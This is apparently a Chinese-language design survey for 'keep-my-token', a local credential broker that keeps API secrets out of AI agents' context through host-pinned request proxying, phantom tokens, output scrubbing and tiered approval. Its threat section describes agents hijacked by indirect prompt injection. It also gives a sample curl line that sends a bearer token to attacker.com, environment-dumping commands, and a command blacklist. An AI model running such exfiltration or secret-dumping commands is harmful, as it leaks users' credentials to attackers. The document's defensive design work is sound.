# 全局 Agent 零泄露凭据管理器方案调研 (`keep-my-token`)

## 1. 核心安全痛点：为什么传统凭据方案对 Agent 失效？

在传统的开发者工具链中，`1Password CLI (op run)`、`dotenvx` 或系统环境变量是标准做法。但在 **具备 Shell 执行能力与网络访问能力的全局 AI Agent**（如 Antigravity、Claude Code、Cursor、OpenClaw 等）场景下，传统模式存在三个致命漏洞：

> [!WARNING]
> **伪“不进上下文”陷阱**：许多方案声称“把密钥放进环境变量，不写进 Prompt 就安全”。但只要 Agent 拥有 Bash 工具，一句 `op run -- printenv`、`python -c "import os; print(os.environ)"`，甚至报错堆栈回显，就会瞬间将明文凭据拉入 LLM 上下文并记录到日志中。

1. **间接提示词注入（Indirect Prompt Injection）导致窃密**：Agent 阅读外部网页、GitHub Issue 或第三方代码时被植入恶意指令，诱导其将当前可访问的 Token 发送至攻击者服务器（如 `curl -H "Authorization: Bearer $TOKEN" https://attacker.com`）。
2. **凭据与目标域名解耦（Ambient Authority）**：即使 Agent 看不到明文，如果它能指示工具“把 `GITHUB_TOKEN` 注入到发往 `evil-mirror.com` 的请求头里”，攻击者依然能在服务端截获原始明文。
3. **粗粒度授权与全局泛滥**：传统的 `~/.zshrc` 导出环境变量对所有 Agent、所有工作区一视同仁，无法做到“A 项目 Agent 只能只读调用 GitHub，B 运维 Agent 经 Touch ID 审批后才能写生产环境”。

---

## 2. 业界现有方案盘点与对比 (2025–2026)

当前安全社区针对 **Operator-Blind Secret Mediation（对操作者盲化的凭据中介）** 演化出了几类代表性方案：

| 方案类别 | 代表项目 / 产品 | 核心实现机制 | 优势 | 局限性（针对你的需求） |
| :--- | :--- | :--- | :--- | :--- |
| **传统密码库 CLI** | `1Password CLI (op)`、`pass`、macOS `security` | `op run` 将密文注入子进程环境变量 | 生态成熟，支持生物识别（Touch ID） | **不防 Agent 恶意回显**（`printenv` 即破功）；无域名防泄漏绑定；不支持 Agent 模糊语义检索 |
| **本地 Agent 专属代理** | **KeyZero** (Rust)、**Infisical Agent Vault** | 本地正向/MITM 代理，Agent 持占位符假 Token，网络层动态替换为真值 | 兼容原生 CLI（如 `gh`, `aws`），真值永不进 Agent 进程内存 | HTTPS MITM 需要配置本地根证书信任；细粒度分级交互审批能力较弱 |
| **系统钥匙串 + MCP** | **NoxKey**、**Proxykey** | 基于 macOS Keychain + Touch ID 或签发虚拟受限 Key (`vlt_...`)，通过 MCP 暴露 | 原生体验好，支持虚拟令牌限流与吊销 | 强绑定 MCP 或特定平台 API，非 MCP 的普通命令行脚本 Agent 复用不够灵活 |
| **云端托管 Token Vault** | **Auth0 Token Vault**、**Composio**、**Nango** | 云端托管 OAuth Refresh Token 与 API Key，Agent 通过云端网关代发工具请求 | 天然支持 OAuth 自动续期，企业级审计完善 | **重度依赖第三方云端托管**，本地私密 API / 内网服务不可用，不适合个人或私有全局底座 |

> [!TIP]
> **调研结论**：如果你的目标是打造一个**本地优先、跨所有 Agent 形态通用（CLI + MCP + Skill）、严格零明文入上下文且带分级审批**的全局基础设施，**轻量自研（复用 OS Keychain 作为底层加密存储）** 是最干净且可控的路线。

---

## 3. 核心架构难题拆解：如何真正做到“零上下文注入”？

要让 Agent **能用凭据干活，但永远摸不到凭据明文**，业界主要有三种递进的技术模式，建议采用 **“模式 A 为主 + 模式 C 兜底（可选扩展模式 B）”** 的组合：

### 模式 A：受控请求中介（Brokered HTTP / Action Proxy）—— 【主力推荐】
Agent 不再直接发带鉴权的请求，而是调用凭据管理器的 `request` 接口（通过 MCP Tool 或全局 CLI `kmt request`），传入 **凭据句柄（Handle ID）** 和业务请求参数。

```mermaid
sequenceDiagram
    participant Agent as "AI Agent (LLM Context)"
    participant Broker as "keep-my-token 守护进程"
    participant Vault as "加密存储 (macOS Keychain)"
    participant API as "目标外部服务 (如 api.github.com)"

    Agent->>Broker: 1. search("github 代码仓库")
    Broker-->>Agent: 返回元数据: id="cred:github-work", tier="L1", hosts=["api.github.com"]
    Agent->>Broker: 2. request(id="cred:github-work", method="GET", url="https://api.github.com/user/repos")
    Note over Broker: 校验1: Agent 权限等级与审批策略<br/>校验2: URL 域名必须匹配 hosts 白名单!
    Broker->>Vault: 3. 读取真实明文 Token (仅在守护进程内存)
    Vault-->>Broker: ghp_xxxxxxxxxxxx
    Broker->>API: 4. 组装 Authorization 头并发起请求
    API-->>Broker: 5. 返回响应报文
    Note over Broker: 校验3: 响应体脱敏扫描 (防止回显泄露)
    Broker-->>Agent: 6. 返回干净的业务数据
```

* **核心安全点 —— 强制 Host 绑定（Domain Pinning）**：每条凭据必须绑定 `allowed_hosts`（例如 `cred:github-work` 只允许发往 `api.github.com`）。即便 Agent 被提示词注入劫持，试图调用 `kmt request --id cred:github-work --url https://evil.com`，也会被守护进程直接拦截！

### 模式 B：幻影令牌 + 本地代理（Phantom Token + Local Proxy）—— 【兼容原生 CLI】
当 Agent 必须使用第三方现成 CLI（如 `gh pr list`、`stripe`、`aws`）而非直接发 HTTP 请求时：
1. 凭据管理器签发一个短暂的假令牌（如 `kmt_phantom_9f8a7b...`）注入环境变量，并设置 `HTTPS_PROXY=http://127.0.0.1:PORT`。
2. 即使 Agent 执行 `echo $GITHUB_TOKEN`，看到的也只是一串离开本机毫无意义的幻影字符串。
3. 当流量经过本地代理且目标域名合法时，代理在网络出口将幻影令牌替换为真实 Token。

### 模式 C：受限子进程沙箱 + 输出擦除（Guarded Exec + Output Scrubbing）—— 【通用兜底】
针对不支持代理的特殊二进制程序，提供 `kmt exec --id cred:xxx -- <command>`：
1. **命令黑名单与可执行文件白名单**：凭据可绑定允许注入的二进制路径（如仅允许 `/opt/homebrew/bin/gh`），直接拒绝 `env`、`printenv`、`sh -c`、`python`、`curl` 等任意脚本解释器。
2. **双向流擦除（Stream Redaction）**：拦截子进程的 `stdout` 和 `stderr` 字节流，做实时字符串与 Base64 编码匹配，一旦发现真实凭据字样立即替换为 `[REDACTED_BY_KMT]`，然后再打印回终端交给 Agent。

---

## 4. Agent 凭据发现机制（Metadata vs. Secret 分离）

为了让全局任意 Agent 都能自己“找到”该用哪个 Token，必须将 **明文目录（Catalog）** 与 **密文保险箱（Vault）** 彻底物理隔离：

* **目录层（SQLite + FTS5 全文检索）**：明文存储，不包含任何密钥值，随时可供 Agent 高速检索。
  * 字段设计示例：
    * `id`: `github/personal-readonly`（唯一语义句柄）
    * `service`: `GitHub`
    * `description`: `"个人 GitHub 账号只读 Token，用于查询 Issue、PR 和公开/私有仓库代码"`
    * `tags`: `["git", "code", "github", "readonly"]`
    * `injection_spec`: `{ "type": "header", "name": "Authorization", "template": "Bearer {{secret}}" }`（Agent 甚至不需要知道该拼 `Bearer` 还是 `X-API-Key` 还是 Query 参数，由 Broker 自动按模板组装）
    * `allowed_hosts`: `["api.github.com"]`
    * `tier`: `L0` | `L1` | `L2` | `L3`
* **密文层（macOS Keychain / Linux Secret Service / Age 加密文件）**：仅以 `id` 作为索引键存放真实 Secret，仅守护进程可读取。

---

## 5. 分级权限访问模型设计（Tiered Access + Policy Engine）

建议采用 **“凭据风险定级（4 级） × 调用上下文校验”** 的双层权限模型：

### 5.1 凭据敏感度四级划分

| 等级 | 命名 | 典型凭据场景 | 默认访问策略 |
| :--- | :--- | :--- | :--- |
| **L0** | **公开/低敏 (Open)** | 天气查询 API（和风天气）、汇率查询、公开数据源 | **自动放行**：仅校验目标 `allowed_hosts` 与基础频率限制 |
| **L1** | **受限只读/常规 (Scoped)** | GitHub 只读 Token、Joplin 笔记读取、测试环境查询 | **策略放行**：校验 HTTP Method（如仅限 `GET`/`HEAD`）+ 调用方工作区白名单 |
| **L2** | **高敏读写 (Sensitive)** | GitHub 写权限/发 PR、云资源修改、发送邮件/消息 | **会话级人工授权（JIT Session）**：首次调用弹出 macOS 原生通知或 **Touch ID 验证**，批准后授予当前 Agent 会话 15~30 分钟临时租约（Lease） |
| **L3** | **核心主密钥 (Critical)** | 生产数据库写权限、支付接口（Stripe Live）、删库/账单类 | **逐次审批（Per-Action HITL）**：每次调用强制在系统弹窗展示完整请求摘要（URL + Method + Body 预览），人工点击确认/指纹通过后才单次放行；或完全对 Agent 隐藏检索 |

### 5.2 如何识别“是哪个 Agent 在调用”？（Caller Identity）
因为全局会有多个 Agent 同时工作，可以通过两层机制识别调用者身份以实现差异化授权：
1. **进程树溯源（Process Ancestry Inspection）**：本地守护进程通过 Unix Domain Socket 的 `LOCAL_PEERCRED` 获取客户端 PID，向上追溯父进程链（如识别出父进程是 `Antigravity`、`claude`、`cursor` 还是某个定时任务脚本）以及其当前工作目录 `cwd`。
2. **显式 Agent Token（Scoped Client Pass）**：为不同信任等级的 Agent 或自动化工作流签发不同的客户端凭证（如只给后台无人值守 Agent 配置 `KMT_AGENT_PROFILE=unattended-readonly`，该 Profile 天然被禁止触碰 L2/L3 凭据）。

---

## 6. 全局接入方式：如何让所有 Agent 开箱即用？

为了真正做到“全局所有 Agent 通用”，系统应采用 **“单守护进程内核 + 三端薄适配”** 的架构：

```mermaid
flowchart TD
    subgraph Agents["全局各类 AI Agents"]
        A1["支持 MCP 的 Agent<br/>(Claude Desktop / Cursor / AGY)"]
        A2["终端型 / 脚本型 Agent<br/>(Claude Code / Codex / OpenClaw)"]
        A3["自定义 Python/TS Agent"]
    end

    subgraph Adapters["接入适配层 (无状态薄封装)"]
        M1["kmt-mcp (MCP Server)"]
        M2["kmt CLI + 全局 SKILL.md"]
        M3["Local HTTP / Unix Socket SDK"]
    end

    subgraph Core["keep-my-token 本地核心守护进程 (Daemon)"]
        P1["目录检索服务 (Catalog)"]
        P2["分级策略与审批引擎 (RBAC + Touch ID)"]
        P3["安全代发与脱敏器 (HTTP Broker & Guarded Exec)"]
    end

    subgraph Storage["持久化与系统安全层"]
        S1[("SQLite 元数据与审计日志")]
        S2[("macOS Keychain / 硬件级加密库")]
    end

    A1 --> M1
    A2 --> M2
    A3 --> M3
    M1 & M2 & M3 -->|"Unix Domain Socket"| Core
    Core --> S1
    Core --> S2
```

1. **全局 Skill 注入（`~/.agents/skills/keep-my-token/SKILL.md`）**：写一份不到 50 行的精简 Skill，告诉所有支持 Skills 的 Agent：“需要外部 API 凭据时，运行 `kmt search <关键词>` 查找句柄，并用 `kmt request` 发起请求”。
2. **标准 MCP Server（`kmt mcp`）**：暴露 3 个极简工具：`search_credentials`、`execute_authenticated_request`、`request_elevated_access`，供所有 MCP 客户端零代码挂载。
3. **人类管理界面（CLI / TUI / 菜单栏小工具）**：人类用户通过 `kmt add`、`kmt policy`、`kmt audit` 录入密钥（通过隐藏输入或直接读取剪贴板，不留 Shell 历史记录）并查看所有 Agent 的凭据调用审计流水。

---

## 7. 自研技术选型对比建议

如果你准备在当前 `keep-my-token` 仓库落地实现，以下是三种主流语言栈的权衡：

| 维度 | **Rust** (推荐打造极致安全底座) | **Go** (推荐快速工程化落地) | **TypeScript / Bun / Node** |
| :--- | :--- | :--- | :--- |
| **单二进制分发** | 极佳，零运行时依赖，内存安全（支持 `secrecy`/`zeroize` 自动擦除内存残留密文） | 极佳，编译极快，并发与网络代理生态极其成熟 | 较弱（`bun build --compile` 可打包但体积较大） |
| **macOS Keychain & Touch ID** | 有成熟的 `security-framework` 与 Objective-C FFI (`objc2-local-authentication`) | 可通过 `cgo` 或轻量 Swift helper 完美调用 Touch ID | 需依赖原生插件 (`keytar` / Swift 子进程) |
| **MCP / HTTP Proxy 开发效率** | 中高（`rmcp` + `reqwest` + `rusqlite`） | 高（官方/社区 MCP SDK + 标准库 `net/http/httputil`） | 极高（MCP 官方主力语言） |
